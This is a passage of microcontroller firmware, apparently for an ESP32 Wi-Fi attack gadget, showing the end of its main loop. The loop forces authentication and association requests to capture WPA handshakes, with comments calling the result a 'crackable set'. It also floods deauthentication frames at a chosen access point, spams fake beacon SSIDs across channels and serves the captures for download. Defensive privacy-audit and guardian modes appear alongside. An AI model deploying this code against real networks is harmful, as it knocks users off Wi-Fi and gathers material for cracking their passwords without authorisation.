      lastHsAssoc = millis();
      if (assocStep == 0) { sendAuthReq(aps[apSel]);  assocStep = 1; }
      else                { sendAssocReq(aps[apSel]); assocStep = 0; }
      esp_wifi_set_channel(lockChan, WIFI_SECOND_CHAN_NONE);
    }
    // Auto-stop: once we have a crackable set, wait a short grace window for any
    // stragglers, then close the pcap. More frames don't improve the crack.
    if (HS_GOT && !hsSaved) {
      if (!gotAtMs) gotAtMs = millis();
      else if (millis() - gotAtMs > 2000) { stopCapture(); hsSaved = true; }
    }
  }
  if (screen == PRIVACY) PrivacyAudit::loop();   // channel hop + age out stale clients
  if (screen == GUARD)   Guardian::loop();       // sweep + promote pending alerts
  if (screen == DEAUTH && millis() - lastDeauth > 100) { lastDeauth = millis(); sendDeauth(aps[apSel], 8); }
  if (screen == BEACONSPAM && millis() - lastBeacon > 10) {
    lastBeacon = millis();
    for (int i = 0; i < SPAM_N; i++) sendBeacon(SPAM_SSIDS[i], beaconChan);
    beaconChan = (beaconChan == 1) ? 6 : (beaconChan == 6) ? 11 : 1;
  }
  if (screen == DOWNLOAD) server.handleClient();

  ledService();
  if (millis() - lastDraw > 150) { lastDraw = millis(); draw(); }
}
